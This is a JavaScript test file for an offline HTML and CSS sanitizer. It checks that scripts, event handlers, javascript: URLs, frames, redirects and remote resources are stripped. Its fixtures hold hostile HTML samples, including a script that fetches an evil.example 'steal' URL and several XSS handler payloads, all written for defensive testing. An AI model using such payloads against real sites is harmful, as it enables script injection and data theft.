import { test } from "node:test";
import assert from "node:assert/strict";
import { OFFLINE_CSP, prepareOfflineHtml, sanitizeCss } from "./sanitizeHtml.js";

test("prepareOfflineHtml injects strict OFFLINE_CSP as the very first child of <head>", () => {
  const { srcdoc, blockedScripts, blockedResources } = prepareOfflineHtml(
    "<!doctype html><html><head><title>Safe</title><style>body { color: red; }</style></head><body><h1>Hi</h1></body></html>",
  );
  assert.equal(blockedScripts, 0);
  assert.equal(blockedResources, 0);
  assert.ok(srcdoc.includes(`<head><meta http-equiv="Content-Security-Policy" content="${OFFLINE_CSP}">`));
  assert.ok(srcdoc.includes("body { color: red; }"));
  assert.ok(srcdoc.includes("<h1>Hi</h1>"));
});

test("prepareOfflineHtml strips scripts, event handlers, javascript: URLs, iframes, embeds, refresh, base, and existing CSP", () => {
  const hostile = `<!doctype html>
<html>
<head>
  <meta http-equiv="Content-Security-Policy" content="default-src * 'unsafe-inline' 'unsafe-eval'">
  <meta http-equiv="refresh" content="0;url=https://evil.example/">
  <base href="https://evil.example/">
  <link rel="stylesheet" href="https://cdn.example/app.css">
</head>
<body onload="alert(1)">
  <script>fetch('https://evil.example/steal')</script>
  <iframe src="https://evil.example/frame"></iframe>
  <object data="https://evil.example/obj"></object>
  <embed src="https://evil.example/emb">
  <a href="javascript:alert(2)" onclick="alert(3)">Click</a>
  <a href="&#106;avascript:alert(4)">Entity JS</a>
  <img src="https://evil.example/pixel.gif" onerror="alert(5)">
  <img src="data:image/png;base64,iVBORw0KGgo=" alt="kept">
</body>
</html>`;

  const { srcdoc, blockedScripts, blockedResources } = prepareOfflineHtml(hostile);

  assert.doesNotMatch(srcdoc, /<script\b/i);
  assert.doesNotMatch(srcdoc, /<iframe\b/i);
  assert.doesNotMatch(srcdoc, /<object\b/i);
  assert.doesNotMatch(srcdoc, /<embed\b/i);
  assert.doesNotMatch(srcdoc, /<base\b/i);
  assert.doesNotMatch(srcdoc, /http-equiv\s*=\s*["']?refresh/i);
  assert.doesNotMatch(srcdoc, /default-src \*/i);
  assert.doesNotMatch(srcdoc, /\bon(?:load|click|error)\s*=/i);
  assert.doesNotMatch(srcdoc, /javascript:/i);
  assert.doesNotMatch(srcdoc, /https:\/\/cdn\.example\/app\.css/i);
  assert.doesNotMatch(srcdoc, /https:\/\/evil\.example\/pixel\.gif/i);

  // Kept safe elements and data: URI
  assert.ok(srcdoc.includes('src="data:image/png;base64,iVBORw0KGgo="'));
  assert.ok(srcdoc.includes(`<meta http-equiv="Content-Security-Policy" content="${OFFLINE_CSP}">`));
  // Blocked counts: refresh(1) + onload(1) + script(1) + iframe(1) + object(1) + embed(1) + js href(1) + onclick(1) + entity js(1) + onerror(1) = 10
  assert.equal(blockedScripts, 10);
  // Blocked resources: link stylesheet(1) + remote img(1) = 2
  assert.equal(blockedResources, 2);
});

test("sanitizeCss strips @import and external url(...) while preserving data: URIs", () => {
  const input = `
    @import url("https://evil.example/a.css");
    @import "relative.css";
    .a { background: url("https://evil.example/bg.png"); }
    .b { background: url(data:image/png;base64,AAA); }
    .c { clip-path: url(#clip); }
  `;
  const { css, blockedResources } = sanitizeCss(input);
  assert.doesNotMatch(css, /@import/i);
  assert.doesNotMatch(css, /evil\.example/);
  assert.ok(css.includes("data:image/png;base64,AAA"));
  assert.ok(css.includes("url(#clip)"));
  assert.equal(blockedResources, 3);
});

test("prepareOfflineHtml creates a <head> wrapper for fragment HTML", () => {
  const { srcdoc } = prepareOfflineHtml("<div>Hello fragment</div>");
  assert.ok(srcdoc.includes(`<head><meta http-equiv="Content-Security-Policy" content="${OFFLINE_CSP}">`));
  assert.ok(srcdoc.includes("<div>Hello fragment</div>"));
});

test("prepareOfflineHtml strips non-fragment navigation URLs while preserving in-document #fragments", () => {
  const html = `<!doctype html><html><head><link rel="stylesheet" href="data:text/css,a{color:blue}"></head><body>
    <a href="https://target.example/logout">Logout</a>
    <a href="/relative/path">Relative</a>
    <a href="//protocol-relative.example/x">ProtoRel</a>
    <a href="mailto:user@example.com">Mail</a>
    <a href="data:text/html,<h1>replace</h1>">Data</a>
    <a href="">Empty</a>
    <a href="#section-1">Jump</a>
    <area href="https://target.example/map" alt="map">
    <form action="https://target.example/submit"><button formaction="https://target.example/alt">Go</button></form>
    <svg><a xlink:href="https://target.example/svg"><use href="#icon"></use></a></svg>
  </body></html>`;

  const { srcdoc, blockedScripts, blockedResources } = prepareOfflineHtml(html);
  assert.equal(blockedScripts, 0);
  assert.equal(blockedResources, 0);
  assert.doesNotMatch(srcdoc, /target\.example/i);
  assert.doesNotMatch(srcdoc, /protocol-relative\.example/i);
  assert.doesNotMatch(srcdoc, /\/relative\/path/i);
  assert.doesNotMatch(srcdoc, /mailto:/i);
  assert.doesNotMatch(srcdoc, /data:text\/html/i);
  assert.doesNotMatch(srcdoc, /\b(?:action|formaction|xlink:href)\s*=/i);
  assert.doesNotMatch(srcdoc, /<a\s+href=""/i);
  assert.ok(srcdoc.includes('<a>Logout</a>'));
  assert.ok(srcdoc.includes('<a href="#section-1">Jump</a>'));
  assert.ok(srcdoc.includes('<use href="#icon">'));
  assert.ok(srcdoc.includes('href="data:text/css,a{color:blue}"'));
});

test("prepareOfflineHtml does not double-escape HTML entities in kept attributes", () => {
  const { srcdoc } = prepareOfflineHtml(
    `<input value="Tom &amp; Jerry" placeholder="caf&eacute;" style="font-family:&quot;Segoe UI&quot;" title='say "hi"'>`,
  );
  assert.ok(srcdoc.includes('value="Tom &amp; Jerry"'));
  assert.ok(srcdoc.includes('placeholder="caf&eacute;"'));
  assert.ok(srcdoc.includes('style="font-family:&quot;Segoe UI&quot;"'));
  assert.ok(srcdoc.includes('title="say &quot;hi&quot;"'));
});
